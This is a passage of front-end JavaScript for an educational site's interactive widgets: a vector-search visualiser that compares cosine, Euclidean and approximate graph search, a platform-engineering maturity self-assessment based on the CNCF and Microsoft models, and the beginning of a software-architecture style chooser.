      '<p class="play-msg">Each dot is a product\'s embedding squeezed into two dimensions (real embeddings have hundreds or thousands). Click anywhere on the map to place your own query. <strong>Cosine</strong> compares directions from the centre, so a point far out along the same direction counts as just as similar; <strong>Euclidean</strong> compares positions. <strong>Approximate</strong> search starts at an entry point, hops through a sparse upper layer, then walks a graph of near neighbours, comparing far fewer products and sometimes missing one: raise the beam width (it is never smaller than k) to trade speed for recall, and try Euclidean distance with k = 5 to see more misses. Filtering after the search can return fewer than k results; filtering during it keeps k but visits more of the graph.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); };
    f('metric').value = opt(box, 'metric', 'cosine') === 'l2' ? 'l2' : 'cosine';
    f('k').value = String(Math.max(1, Math.min(8, parseInt(opt(box, 'k', '3'), 10) || 3)));
    if (!f('k').value) f('k').value = '3';
    f('ef').value = '3';
    function ann(dist, efUse, filt) {
      var G = graph(f('metric').value), seen = {}, compared = 0, parent = {}, hopsTop = [], expanded = [];
      function d(i) { if (!(i in seen)) { seen[i] = dist(q, P[i]); compared++; } return seen[i]; }
      var cur = ENTRY; d(cur);
      for (;;) {
        var best = cur;
        G.g1[cur].forEach(function (nb) { if (d(nb) < d(best)) best = nb; });
        if (best === cur) break;
        hopsTop.push([cur, best]); cur = best;
      }
      var topCompared = compared, cand = [cur], res = [], visited = {};
      visited[cur] = true;
      if (!filt || filt(cur)) res.push(cur);
      function worst() { return res.length >= efUse ? seen[res[res.length - 1]] : Infinity; }
      while (cand.length) {
        cand.sort(function (a, b) { return seen[a] - seen[b]; });
        var c = cand.shift();
        if (seen[c] > worst()) break;
        expanded.push(c);
        G.g0[c].forEach(function (nb) {
          if (visited[nb]) return;
          visited[nb] = true;
          var dn = d(nb);
          if (dn < worst()) {
            parent[nb] = c; cand.push(nb);
            if (!filt || filt(nb)) {
              res.push(nb); res.sort(function (a, b) { return seen[a] - seen[b]; });
              if (res.length > efUse) res.pop();
            }
          }
        });
      }
      return { res: res, seen: seen, compared: compared, topCompared: topCompared, hopsTop: hopsTop, expanded: expanded, parent: parent };
    }
    function run() {
      var metric = f('metric').value, k = parseInt(f('k').value, 10) || 3, mode = f('mode').value,
        ef = parseInt(f('ef').value, 10) || 3, cat = f('cat').value, fmode = f('fmode').value;
      f('ef').disabled = mode !== 'ann';
      var dist = metric === 'l2' ? l2 : cosd;
      function match(i) { return cat === 'all' || P[i].cat === cat; }
      var dq = P.map(function (p, i) { return [i, dist(q, p)]; }).sort(function (a, b) { return a[1] - b[1]; });
      var D = {}; dq.forEach(function (r) { D[r[0]] = r[1]; });
      var truth = dq.filter(function (r) { return match(r[0]); }).slice(0, k).map(function (r) { return r[0]; });
      var result = [], dropped = [], compared = N, seenSet = null, info = null, filtered = cat !== 'all';
      if (mode === 'exact') {
        if (filtered && fmode === 'post') {
          var topk = dq.slice(0, k).map(function (r) { return r[0]; });
          result = topk.filter(match); dropped = topk.filter(function (i) { return !match(i); });
        } else {
          result = truth.slice();
          if (filtered) compared = P.filter(function (p, i) { return match(i); }).length;
        }
      } else {
        info = ann(dist, Math.max(k, ef), filtered && fmode === 'pre' ? match : null);
        var annTop = info.res.slice(0, k);
        if (filtered && fmode === 'post') { result = annTop.filter(match); dropped = annTop.filter(function (i) { return !match(i); }); }
        else result = annTop;
        compared = info.compared; seenSet = info.seen;
      }
      var found = result.filter(function (i) { return truth.indexOf(i) >= 0; }).length;
      /* picture */
      var svg = '<path class="dv-axis" d="M10 ' + MID + ' H' + (S - 10) + ' M' + MID + ' 10 V' + (S - 10) + '"/>';
      if (info) {
        var G = graph(metric);
        Object.keys(G.g0).forEach(function (i) {
          G.g0[i].forEach(function (j) { if (+j > +i) svg += '<path class="dv-edge" d="M' + sx(P[i].x) + ' ' + sy(P[i].y) + ' L' + sx(P[j].x) + ' ' + sy(P[j].y) + '"/>'; });
        });
      }
      if (result.length) {
        if (metric === 'cosine') {
          var qa = Math.atan2(q.y, q.x), spread = 0.035;
          result.forEach(function (i) {
            var da = Math.abs(Math.atan2(P[i].y, P[i].x) - qa);
            if (da > Math.PI) da = 2 * Math.PI - da;
            spread = Math.max(spread, da);
          });
          var pts = [];
          for (var s = 0; s <= 16; s++) { var a = qa - spread + (2 * spread) * s / 16; pts.push(sx(Math.cos(a) * 1.08) + ' ' + sy(Math.sin(a) * 1.08)); }
          svg += '<path class="dv-cone" d="M' + MID + ' ' + MID + ' L' + pts.join(' L') + ' Z"/>';
        } else {
          svg += '<circle class="dv-cone" cx="' + sx(q.x) + '" cy="' + sy(q.y) + '" r="' + (D[result[result.length - 1]] * SC).toFixed(1) + '"/>';
        }
      }
      if (metric === 'cosine') {
        var nq = Math.sqrt(q.x * q.x + q.y * q.y) || 1;
        svg += '<path class="dv-link" d="M' + MID + ' ' + MID + ' L' + sx(q.x / nq * 1.08) + ' ' + sy(q.y / nq * 1.08) + '"/>';
      }
      result.forEach(function (i) { svg += '<path class="dv-link" d="M' + sx(q.x) + ' ' + sy(q.y) + ' L' + sx(P[i].x) + ' ' + sy(P[i].y) + '"/>'; });
      if (info) {
        info.hopsTop.forEach(function (h) { svg += '<path class="dv-hop" stroke-dasharray="5 3" d="M' + sx(P[h[0]].x) + ' ' + sy(P[h[0]].y) + ' L' + sx(P[h[1]].x) + ' ' + sy(P[h[1]].y) + '"/>'; });
        info.expanded.forEach(function (c) {
          var p0 = info.parent[c];
          if (p0 != null) svg += '<path class="dv-hop" d="M' + sx(P[p0].x) + ' ' + sy(P[p0].y) + ' L' + sx(P[c].x) + ' ' + sy(P[c].y) + '"/>';
        });
      }
      P.forEach(function (p, i) {
        var cls = 'dv-pt';
        if (filtered && !match(i)) cls += ' is-out';
        if (seenSet ? (i in seenSet) : (mode === 'exact' && (!filtered || fmode === 'post' || match(i)))) cls += ' is-seen';
        if (result.indexOf(i) >= 0) cls += ' is-hit';
        svg += '<circle class="' + cls + '" cx="' + sx(p.x) + '" cy="' + sy(p.y) + '" r="' + (i === ENTRY && info ? 6 : 5) + '" style="fill:' + CATS[p.cat][1] + '"><title>' + esc(p.name) + ' (' + CATS[p.cat][0] + ')</title></circle>';
      });
      var used = [];
      result.concat(dropped).forEach(function (i) {
        var x = MID + P[i].x * SC, y = MID - P[i].y * SC + 3, right = x < 225;
        while (used.some(function (u) { return Math.abs(u - y) < 10; })) y += 10;
        used.push(y);
        svg += '<text class="dv-l" x="' + (right ? x + 8 : x - 8).toFixed(1) + '" y="' + y.toFixed(1) + '"' + (right ? '' : ' text-anchor="end"') + '>' + esc(P[i].name) + '</text>';
      });
      if (info) svg += '<text class="dv-l" x="' + (MID + P[ENTRY].x * SC + 8).toFixed(1) + '" y="' + (MID - P[ENTRY].y * SC - 7).toFixed(1) + '">entry</text>';
      svg += '<circle class="dv-q" cx="' + sx(q.x) + '" cy="' + sy(q.y) + '" r="6"/>';
      $('[data-o=pic]', box).innerHTML = svg;
      /* results */
      $('[data-o=qname]', box).textContent = qname;
      function score(i) { return metric === 'cosine' ? 'cos ' + (1 - D[i]).toFixed(3) : 'dist ' + D[i].toFixed(3); }
      var hits = result.map(function (i) {
        return '<li><strong>' + esc(P[i].name) + '</strong> <span class="sc">' + score(i) + '</span> <span class="play-hint">' + CATS[P[i].cat][0] + (truth.indexOf(i) < 0 ? ', not in the true top ' + k : '') + '</span></li>';
      });
      dropped.forEach(function (i) { hits.push('<li class="miss">Removed by the filter: ' + esc(P[i].name) + ' (' + CATS[P[i].cat][0] + ')</li>'); });
      $('[data-o=hits]', box).innerHTML = hits.join('') || '<li class="miss">No results</li>';
      var res = $('[data-o=res]', box), catName = filtered ? CATS[cat][0].toLowerCase() : '', msg;
      if (mode === 'exact') {
        if (filtered && fmode === 'post') msg = 'Exact search took the top ' + k + ' of all ' + N + ' products, then the filter removed ' + dropped.length + ': <strong>' + result.length + ' of ' + k + '</strong> results came back.';
        else if (filtered) msg = 'Exact search compared the query with the ' + compared + ' ' + catName + ' products only and returned the true top ' + truth.length + '.';
        else msg = 'Exact search compared the query with all <strong>' + N + '</strong> products and returned the true top ' + k + '. That is a full scan: fine for thousands of rows, too slow for millions.';
      } else {
        msg = 'The search hopped ' + info.hopsTop.length + ' time' + (info.hopsTop.length === 1 ? '' : 's') + ' on the upper layer, then walked the bottom layer, comparing the query with <strong>' + compared + ' of ' + N + '</strong> products (' + Math.round(compared / N * 100) + '%). ';
        if (filtered && fmode === 'post') msg += 'The filter then removed ' + dropped.length + ', leaving ' + result.length + ' of ' + k + '. ';
        msg += 'It found <strong>' + found + ' of the true top ' + truth.length + '</strong> (recall ' + (truth.length ? Math.round(found / truth.length * 100) : 100) + '%).';
      }
      res.className = 'play-result ' + (found === truth.length && result.length === truth.length ? 'ok' : 'bad');
      res.innerHTML = msg;
    }
    $all('[data-f]', box).forEach(function (el) { el.addEventListener('change', run); });
    $all('[data-q]', box).forEach(function (b) {
      b.addEventListener('click', function () { var s = QS[+b.getAttribute('data-q')]; q = { x: s[1], y: s[2] }; qname = s[0]; run(); });
    });
    $('[data-o=pic]', box).addEventListener('click', function (e) {
      var svgEl = e.currentTarget, r = svgEl.getBoundingClientRect();
      if (!r.width) return;
      var x = ((e.clientX - r.left) / r.width * S - MID) / SC, y = (MID - (e.clientY - r.top) / r.height * S) / SC;
      if (Math.abs(x) < 0.02 && Math.abs(y) < 0.02) x = 0.02;
      q = { x: Math.max(-1.1, Math.min(1.1, x)), y: Math.max(-1.1, Math.min(1.1, y)) };
      qname = 'your point (' + q.x.toFixed(2) + ', ' + q.y.toFixed(2) + ')';
      run();
    });
    run();
  };

  /* maturity: platform engineering self-assessment (CNCF model or Microsoft capability model) */
  var MAT = {
    cncf: {
      title: 'Platform maturity self-assessment (CNCF model)',
      source: 'CNCF Platform Engineering Maturity Model',
      lvls: ['Provisional', 'Operational', 'Scalable', 'Optimizing'],
      aspects: [
        { k: 'inv', n: 'Investment', q: 'How are staff and funds allocated to platform capabilities?',
          l: [['Voluntary or temporary', 'People build shared tools on the side, out of necessity. Nobody is funded to keep them going.'],
              ['Dedicated team', 'A central team is funded to provide common capabilities, usually as a cost centre driven by requests.'],
              ['As product', 'The platform is funded like a product: a product manager, user research and a roadmap tied to value.'],
              ['Enabled ecosystem', 'Core maintainers fund and enable specialists and product teams to add capabilities through the platform.']],
          mv: ['Fund a small dedicated team (even two or three people) for the most painful shared capability, with a one-page charter.',
               'Add a platform product manager, user research and a roadmap; fund the platform by the value it delivers, not tickets closed.',
               'Give security, data and SRE specialists a funded way to ship their capabilities through the platform.'] },
        { k: 'adop', n: 'Adoption', q: 'Why and how do users discover and use the platform and its capabilities?',
          l: [['Erratic', 'Some teams find shared tools by word of mouth. Use is sporadic and inconsistent.'],
              ['Extrinsic push', 'Use is driven by mandates, incentives or governance rather than by the platform being better.'],
              ['Intrinsic pull', 'Teams choose the platform because it is clearly easier and better than doing it themselves.'],
              ['Participatory', 'Users contribute fixes and new capabilities back. The platform is co-owned.']],
          mv: ['Choose the default way for one common journey (such as a new HTTP service), document it and announce it.',
               'Replace mandates with a better experience: measure friction, fix the top three pains, add onboarding and champions.',
               'Publish an InnerSource contribution guide with CODEOWNERS and trusted committers so teams can add golden paths.'] },
        { k: 'intf', n: 'Interfaces', q: 'How do users interact with and consume platform capabilities?',
          l: [['Custom processes', 'Every capability is requested a different way: tickets, emails or asking the right person.'],
              ['Standard tooling', 'Consistent tools, documented templates and golden paths exist, but still need expertise and support.'],
              ['Self-service solutions', 'Users serve themselves through a portal, CLI or API with little help from the platform team.'],
              ['Integrated services', 'Capabilities live in the tools teams already use; many are provisioned automatically and compose.']],
          mv: ['Write down the standard way to fulfil the three most common requests and turn each into a template.',
               'Put those templates behind one self-service interface (portal, CLI or API) that needs no ticket for the common case.',
               'Bring capabilities into Git, the IDE and chat, and provision observability and identity automatically.'] },
        { k: 'ops', n: 'Operations', q: 'How are platforms and their capabilities planned, developed and maintained?',
          l: [['By request', 'Work happens when someone asks. Tools are built for one team and rarely maintained.'],
              ['Centrally tracked', 'Shared capabilities are inventoried with owners and versions, but rollouts and upgrades are manual.'],
              ['Centrally enabled', 'The platform team upgrades and patches capabilities centrally, so improvements reach every team.'],
              ['Managed services', 'Capabilities run as managed services with SLOs, support and a lifecycle. Users do not operate them.']],
          mv: ['Inventory every shared capability with an owner, a version and an upgrade plan.',
               'Manage platform configuration through GitOps so upgrades and fixes reach every team without them doing work.',
               'Run each capability as a service with SLOs, on-call, support tiers and a published deprecation policy.'] },
        { k: 'meas', n: 'Measurement', q: 'How is feedback gathered and used to improve the platform?',
          l: [['Ad hoc', 'Feedback is anecdotal and decisions follow whoever shouts loudest.'],
              ['Consistent collection', 'Surveys, usage data and delivery metrics are collected regularly and on purpose.'],
              ['Insights', 'Data is analysed into insights that steer the roadmap, using frameworks such as DORA and SPACE.'],
              ['Quantitative and qualitative', 'System data and user research are combined continuously and tied to business outcomes.']],
          mv: ['Run a short developer survey each quarter and start recording deployments to compute DORA\'s delivery metrics.',
               'Review metrics and feedback every month and let them change the roadmap; publish what changed.',
               'Pair system metrics with interviews and friction logs, and link platform metrics to business outcomes.'] }
      ],
      presets: {
        startup: ['Start-up', [1, 1, 1, 1, 1], 'A 40-person start-up on one cloud: two engineers keep shared CI and Terraform alive between product work.'],
        scaleup: ['Scale-up', [2, 2, 1, 2, 1], 'A scale-up of about 160 engineers, like the shop in 2024: a new platform team, tools pushed by mandate, every request a ticket, no metrics yet.'],
        enterprise: ['Enterprise', [3, 2, 3, 3, 2], 'A large enterprise with a funded platform product and self-service for common paths, where adoption still depends on mandates.']
      }
    },
    microsoft: {
      title: 'Platform capability self-assessment (Microsoft model)',
      source: 'Microsoft Platform Engineering Capability Model',
      lvls: ['Initial', 'Repeatable', 'Defined', 'Managed', 'Optimized'],
      aspects: [
        { k: 'inv', n: 'Investment', q: 'How are staff and funds allocated to platform capabilities?',
          l: [['Voluntary', 'Shared capabilities are built out of necessity by people on top of their day job.'],
              ['Ad hoc contributions', 'Teams form reactively to tackle specific cross-cutting problems.'],
              ['Dedicated team', 'A centrally funded team provides common capabilities, treated as a cost centre.'],
              ['Scalable as a product', 'Staffed and funded like a product team, with product management, design and a roadmap.'],
              ['Enabled ecosystem', 'Teams across the organisation have funding to contribute to the platform.']],
          mv: ['Form a small team for the most painful recurring cross-cutting problem.',
               'Make it a dedicated, centrally funded team with persistent staff.',
               'Run the platform like a product: product manager, design, research and a funded roadmap.',
               'Fund contributions from across the organisation and let specialists build on platform frameworks.'] },
        { k: 'adop', n: 'Adoption', q: 'Why and how do users discover and use the platform and its capabilities?',
          l: [['Informal', 'Tools are found by word of mouth and every team picks its own.'],
              ['Mandated', 'Directives require shared services for common cases, which do not fit unusual ones.'],
              ['Advertised', 'The platform team promotes its value with scorecards, champions and communities of practice.'],
              ['Value-driven', 'Teams choose the platform because it reduces their cognitive load.'],
              ['Participatory', 'Teams contribute fixes and features through pull requests and reviews.']],
          mv: ['Document the recommended shared services for the most common cases.',
               'Advertise the value: scorecards, champions and a community of practice.',
               'Make the platform the obvious choice with templates, documentation and support.',
               'Open the platform to contributions with developer advocates and a review process.'] },
        { k: 'gov', n: 'Governance', q: 'How do users get access to what they need while cost, data and IP stay managed?',
          l: [['Independent', 'Manual gatekeeping per project; problems are handled after they happen.'],
              ['Documented', 'Policies are written down and shared, reviewed through tickets and applied unevenly.'],
              ['Standardized', 'Policies and role-based access are managed centrally and audited regularly.'],
              ['Integrated', 'Policy as code is built into templates and pipelines ("start right", "stay right").'],
              ['Predictive', 'Analytics anticipate risks; "get right" campaigns update existing apps; access adapts to context.']],
          mv: ['Write down security and compliance policies and a set of standard roles.',
               'Standardise policies centrally with role-based access and regular audits.',
               'Move policies into code inside templates and CI/CD, with least privilege and real-time monitoring.',
               'Use analytics to spot risks early and run campaigns that bring older apps up to standard.'] },
        { k: 'prov', n: 'Provisioning and management', q: 'How do users create, deploy and manage resources?',
          l: [['Manual', 'Developers set up infrastructure by hand, each team differently, gated by manual reviews.'],
              ['Coordinated', 'Requests go through a central ticketing system and a team provisions by hand.'],
              ['Paved', 'Infrastructure as code templates and golden paths are standard across teams.'],
              ['Automated', 'Self-service provisioning with governance checks built into the pipelines.'],
              ['Adaptive', 'The platform predicts demand and provisions or releases resources by itself.']],
          mv: ['Route requests through one system and share the scripts teams already use.',
               'Adopt infrastructure as code templates and golden paths across all teams.',
               'Automate provisioning behind self-service with compliance checks in the workflow.',
               'Predict demand from usage and scale resources automatically.'] },
        { k: 'intf', n: 'Interfaces', q: 'How do users interact with and consume platform capabilities?',
          l: [['Custom processes', 'Knowledge of how to request things passes from person to person.'],
              ['Local standards', 'Each team defines its own standards and tools.'],
              ['Standard tooling', 'Organisation-wide templates and golden paths exist but still need expert help.'],
              ['Self-service solutions', 'Consistent, discoverable self-service that needs little support.'],
              ['Integrated services', 'Capabilities live in the CLI, IDE and existing tools; observability is set up automatically.']],
          mv: ['Agree team standards for development environments and diagnostics.',
               'Publish organisation-wide golden paths as documentation and templates.',
               'Turn them into consistent, discoverable self-service.',
               'Integrate capabilities into existing tools and provision observability automatically.'] },
        { k: 'meas', n: 'Measurement and feedback', q: 'How is feedback gathered and success measured?',
          l: [['Ad hoc', 'Metrics are inconsistent and feedback is anecdotal.'],
              ['Structured processes', 'Periodic surveys and forums exist; metrics focus on activity.'],
              ['Consistent', 'Standard feedback collection and frameworks such as DORA or SPACE.'],
              ['Insights', 'Feedback is correlated with performance and business outcomes.'],
              ['Proactive', 'Data is democratised and leading indicators guide what to build next.']],
          mv: ['Set up a regular survey or forum and track basic delivery metrics.',
               'Standardise feedback collection and adopt DORA or SPACE; instrument usage.',
               'Correlate feedback with performance and business outcomes; involve leaders and users.',
               'Test hypotheses before and after delivery and track leading indicators.'] }
      ],
      presets: {
        startup: ['Start-up', [1, 1, 1, 1, 2, 1], 'A 40-person start-up on one cloud: shared tools exist because someone needed them.'],
        scaleup: ['Scale-up', [3, 2, 2, 2, 2, 2], 'A scale-up of about 160 engineers, like the shop in 2024: a dedicated team, mandated tools and ticket-driven provisioning.'],
        enterprise: ['Enterprise', [4, 3, 3, 4, 4, 3], 'A large enterprise with a platform product, automated self-service and policy as code, where adoption is still advertised rather than pulled.']
      }
    }
  };

  PLAY.maturity = function (box) {
    var model = MAT[opt(box, 'model', 'cncf')] ? opt(box, 'model', 'cncf') : 'cncf';
    var nm = id('mat'), root = dbRoot(), M, levels = [];
    function build() {
      M = MAT[model];
      frame(box, M.title, '' +
        '<p class="play-label">Model</p>' +
        '<div class="db-presets" data-o="models">' +
          '<button type="button" class="play-btn ghost sm" data-m="cncf" aria-pressed="' + (model === 'cncf') + '">CNCF: 5 aspects, 4 levels</button>' +
          '<button type="button" class="play-btn ghost sm" data-m="microsoft" aria-pressed="' + (model === 'microsoft') + '">Microsoft: 6 capabilities, 5 levels</button>' +
        '</div>' +
        '<p class="play-label">Start from an example organisation</p>' +
        '<div class="db-presets">' + Object.keys(M.presets).map(function (k) {
          return '<button type="button" class="play-btn ghost sm" data-p="' + k + '" aria-pressed="false">' + esc(M.presets[k][0]) + '</button>';
        }).join('') + '</div>' +
        '<p class="play-hint" data-o="note"></p>' +
        '<p class="play-label">Or pick the statement closest to your organisation today</p>' +
        '<div class="mat-grid">' + M.aspects.map(function (a, i) {
          return '<fieldset class="mat-row"><legend class="visually-hidden">' + esc(a.n) + '</legend><h5>' + esc(a.n) + '</h5><p class="mat-q">' + esc(a.q) + '</p><div class="mat-opts' + (a.l.length === 5 ? ' five' : '') + '">' +
            a.l.map(function (lv, j) {
              return '<label><input type="radio" name="' + nm + '-' + a.k + '" value="' + (j + 1) + '" data-a="' + i + '"><span><strong>' + (j + 1) + '. ' + esc(M.lvls[j]) + ': ' + esc(lv[0]) + '</strong>' + esc(lv[1]) + '</span></label>';
            }).join('') + '</div></fieldset>';
        }).join('') + '</div>' +
        '<div class="mat-result" data-o="res"></div>' +
        '<p class="play-msg">Based on the ' + esc(M.source) + ', paraphrased. A maturity model is a map, not a race: aspects move at different speeds, and the right target for each one depends on your size and goals. <a href="' + root + '/platform-engineering/13-maturity-models.html">Module 13</a> explains both models and how to run an assessment with your teams.</p>');
      $all('[data-m]', box).forEach(function (b) {
        b.addEventListener('click', function () {
          if (b.getAttribute('data-m') === model) return;
          model = b.getAttribute('data-m'); build(); preset(opt(box, 'preset', 'scaleup'));
        });
      });
      $all('[data-p]', box).forEach(function (b) { b.addEventListener('click', function () { preset(b.getAttribute('data-p')); }); });
      $all('input[type=radio]', box).forEach(function (r) {
        r.addEventListener('change', function () {
          levels[+r.getAttribute('data-a')] = +r.value;
          $('[data-o=note]', box).textContent = '';
          $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', 'false'); });
          run();
        });
      });
    }
    function set(vals) {
      levels = vals.slice();
      M.aspects.forEach(function (a, i) {
        var r = $('input[name="' + nm + '-' + a.k + '"][value="' + levels[i] + '"]', box);
        if (r) r.checked = true;
      });
    }
    function preset(k) {
      var p = M.presets[k] || M.presets.scaleup;
      set(p[1]);
      $('[data-o=note]', box).textContent = p[2];
      $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', b.getAttribute('data-p') === k ? 'true' : 'false'); });
      run();
    }
    function run() {
      var max = M.lvls.length, n = M.aspects.length;
      var lo = Math.min.apply(null, levels), hi = Math.max.apply(null, levels);
      var sorted = levels.slice().sort(function (a, b) { return a - b; });
      var median = n % 2 ? sorted[(n - 1) / 2] : (sorted[n / 2 - 1] + sorted[n / 2]) / 2;
      var bars = M.aspects.map(function (a, i) {
        var lv = levels[i];
        return '<div class="mat-bar' + (lv === lo && hi > lo ? ' is-low' : '') + '"><span>' + esc(a.n) + '</span>' +
          '<span class="mb-track" role="img" aria-label="' + esc(a.n) + ': level ' + lv + ' of ' + max + '"><span class="mb-fill" style="width:' + Math.round(lv / max * 100) + '%"></span></span>' +
          '<span class="mb-lvl">' + lv + '. ' + esc(M.lvls[lv - 1]) + '</span></div>';
      }).join('');
      var weak = M.aspects.map(function (a, i) { return { a: a, lv: levels[i] }; })
        .filter(function (x) { return x.lv < max; })
        .sort(function (x, y) { return x.lv - y.lv; }).slice(0, 3);
      var shape;
      if (hi - lo >= 2) shape = 'Your platform is uneven: the strongest aspect is ' + (hi - lo) + ' levels ahead of the weakest. That gap usually hurts more than a low average, because a self-service interface nobody measures, or a product nobody funds, stalls. Close the gap before pushing the leaders further.';
      else if (lo === max) shape = 'Every aspect is at the top level. Few organisations need that everywhere; check that each one still earns its cost.';
      else if (median <= 1.5) shape = 'This is an early platform. That is fine: the thinnest viable platform (a team, a documented golden path and a survey) beats a big programme. Aim one level up in the two weakest aspects, not the top level everywhere.';
      else shape = 'A fairly balanced platform ' + (median % 1 ? 'between level ' + Math.floor(median) + ' (' + esc(M.lvls[Math.floor(median) - 1]) + ') and level ' + Math.ceil(median) + ' (' + esc(M.lvls[Math.ceil(median) - 1]) + ')' : 'around level ' + median + ' (' + esc(M.lvls[median - 1]) + ')') +
        '. Pick the one or two aspects that block your goals and move them one level in the next six to twelve months.';
      $('[data-o=res]', box).innerHTML = '<p class="play-label">Your platform\'s shape</p><div class="mat-bars">' + bars + '</div>' +
        '<p class="play-result ' + (hi - lo >= 2 ? 'bad' : 'ok') + '">' + shape + '</p>' +
        (weak.length ? '<p class="play-label">Next moves for the weakest aspects</p><ol class="mat-next">' + weak.map(function (x) {
          return '<li><strong>' + esc(x.a.n) + ', level ' + x.lv + ' to ' + (x.lv + 1) + ' (' + esc(M.lvls[x.lv]) + '):</strong> ' + esc(x.a.mv[x.lv - 1]) + '</li>';
        }).join('') + '</ol>' : '');
    }
    build();
    preset(opt(box, 'preset', 'scaleup'));
  };

  /* ======================================================================
     Software Architecture playground: archpick (architecture style chooser)
     ====================================================================== */
  PLAY.archpick = function (box) {
    var Q = {
      team: ['Engineering size', 2, [
        ['solo', 'One team (under 10 people)'], ['few', 'A few teams (10 to 50)'],
        ['many', 'Many teams (50 to 300)'], ['huge', 'Hundreds of engineers']]],
      domain: ['Business rules', 1.5, [
        ['simple', 'Simple: forms and CRUD'], ['moderate', 'Moderate business rules'],
        ['complex', 'Complex and changing often']]],
      scale: ['Load', 2, [
        ['low', 'Modest and predictable'], ['spiky', 'Spiky or seasonal (sales)'],
        ['high', 'Very high and growing'], ['extreme', 'Extreme bursts, low latency']]],
      change: ['Pace of change', 1.5, [
        ['slow', 'A release a month is fine'], ['weekly', 'Weekly releases'],
        ['daily', 'Many teams deploying daily, independently']]],
      flow: ['Shape of the work', 2.5, [
        ['request', 'Requests and responses (web, APIs)'], ['events', 'Reacting to events, integrations'],
        ['data', 'Data pipelines and transformations'], ['ai', 'AI features (assistant, retrieval, agents)'],
        ['extensible', 'A product others extend with plug-ins']]],
      ops: ['Operations maturity', 1.5, [
        ['basic', 'Basic: manual deploys, little monitoring'], ['solid', 'Solid CI/CD and monitoring'],
        ['platform', 'A platform team, containers, tracing']]],
      budget: ['Budget and time', 1.5, [
        ['tight', 'Tight: ship fast and cheap'], ['normal', 'Normal'], ['invest', 'Can invest for the long term']]]
    };
    var KEYS = ['team', 'domain', 'scale', 'change', 'flow', 'ops', 'budget'];
    var PRESETS = {
      startup: ['New product', 'solo simple low weekly request basic tight', 'One team must ship a new product this quarter and learn what customers want.'],
      scaleup: ['The shop in 2019', 'few complex spiky daily request solid normal', 'About 80 engineers, flash sales, and teams colliding in one codebase and one deploy queue.'],
      enterprise: ['Large enterprise', 'huge complex high daily events platform invest', 'Hundreds of engineers in many domains, a platform team, and systems that must react to each other.'],
      realtime: ['Ticketing on-sale', 'many moderate extreme daily request platform invest', 'Two million fans try to buy 50,000 seats in the first minute; latency and fairness matter more than cost.'],
      data: ['Data processing', 'few moderate high weekly data solid normal', 'Order, click and warehouse events are cleaned, joined and turned into reports and features every few minutes.'],
      ai: ['AI assistant', 'few moderate spiky weekly ai solid normal', 'A shopping assistant answers questions from product data and reviews and checks order status with tools.']
    };
    /* Scores 0 to 10 per answer. qa: trade-off profile (1 low, 2 medium, 3 high). */
    var S = [
      { id: 'layered', name: 'Layered monolith', fam: 'One deployable, three tiers', m: '04-monoliths-layers-tiers',
        team: { solo: 10, few: 6, many: 2, huge: 1 }, domain: { simple: 10, moderate: 7, complex: 4 }, scale: { low: 10, spiky: 5, high: 3, extreme: 1 },
        change: { slow: 10, weekly: 7, daily: 2 }, flow: { request: 9, events: 4, data: 3, ai: 5, extensible: 3 }, ops: { basic: 10, solid: 8, platform: 5 }, budget: { tight: 10, normal: 7, invest: 4 },
        qa: { Simplicity: 3, Cost: 3, Scalability: 1, Deployability: 1, 'Fault tolerance': 1, Evolvability: 1 },
        why: 'Presentation, business and data layers in one deployable with one database: the fastest way to start, easy to test, debug and run.',
        watch: 'Without enforced boundaries it drifts into a big ball of mud; every change ships everything.' },
      { id: 'modular', name: 'Modular monolith', fam: 'One deployable, enforced modules', m: '04-monoliths-layers-tiers',
        team: { solo: 8, few: 10, many: 7, huge: 4 }, domain: { simple: 6, moderate: 9, complex: 9 }, scale: { low: 9, spiky: 6, high: 5, extreme: 2 },
        change: { slow: 9, weekly: 9, daily: 6 }, flow: { request: 9, events: 6, data: 4, ai: 6, extensible: 5 }, ops: { basic: 8, solid: 10, platform: 7 }, budget: { tight: 8, normal: 10, invest: 8 },
        qa: { Simplicity: 3, Cost: 3, Scalability: 2, Deployability: 2, 'Fault tolerance': 1, Evolvability: 3 },
        why: 'One deployable split into domain modules with public APIs and checked boundaries, so teams own modules and any module can be extracted later.',
        watch: 'Boundaries only hold if a tool enforces them in CI; one database still needs schema ownership per module.' },
      { id: 'hexagonal', name: 'Hexagonal or clean core', fam: 'Structure inside each deployable', m: '05-hexagonal-clean-onion',
        team: { solo: 7, few: 9, many: 7, huge: 6 }, domain: { simple: 3, moderate: 8, complex: 10 }, scale: { low: 6, spiky: 6, high: 6, extreme: 5 },
        change: { slow: 6, weekly: 8, daily: 7 }, flow: { request: 8, events: 7, data: 4, ai: 7, extensible: 6 }, ops: { basic: 6, solid: 8, platform: 8 }, budget: { tight: 4, normal: 8, invest: 10 },
        qa: { Simplicity: 2, Cost: 2, Scalability: 2, Deployability: 2, 'Fault tolerance': 2, Evolvability: 3 },
        why: 'Business rules in a core that depends on nothing, with ports and adapters for the web, databases and providers: tests run fast and technology can be swapped.',
        watch: 'Extra interfaces and mapping are pure overhead for simple CRUD screens.' },
      { id: 'service', name: 'Service-based architecture', fam: 'A handful of coarse services', m: '08-service-architectures',
        team: { solo: 3, few: 9, many: 8, huge: 5 }, domain: { simple: 5, moderate: 8, complex: 8 }, scale: { low: 6, spiky: 7, high: 7, extreme: 4 },
        change: { slow: 6, weekly: 9, daily: 7 }, flow: { request: 8, events: 6, data: 5, ai: 6, extensible: 4 }, ops: { basic: 4, solid: 9, platform: 8 }, budget: { tight: 5, normal: 9, invest: 8 },
        qa: { Simplicity: 2, Cost: 2, Scalability: 2, Deployability: 2, 'Fault tolerance': 2, Evolvability: 2 },
        why: 'Four to a dozen domain services, often sharing a database, deployed separately: much of the benefit of services at a fraction of the operational cost.',
        watch: 'A shared database couples services through the schema; plan which service owns which tables.' },
      { id: 'micro', name: 'Microservices', fam: 'Many small, independently deployed services', m: '08-service-architectures',
        team: { solo: 1, few: 4, many: 9, huge: 10 }, domain: { simple: 2, moderate: 6, complex: 9 }, scale: { low: 2, spiky: 8, high: 10, extreme: 7 },
        change: { slow: 2, weekly: 6, daily: 10 }, flow: { request: 7, events: 8, data: 5, ai: 7, extensible: 4 }, ops: { basic: 0, solid: 5, platform: 10 }, budget: { tight: 1, normal: 5, invest: 10 },
        qa: { Simplicity: 1, Cost: 1, Scalability: 3, Deployability: 3, 'Fault tolerance': 3, Evolvability: 3 },
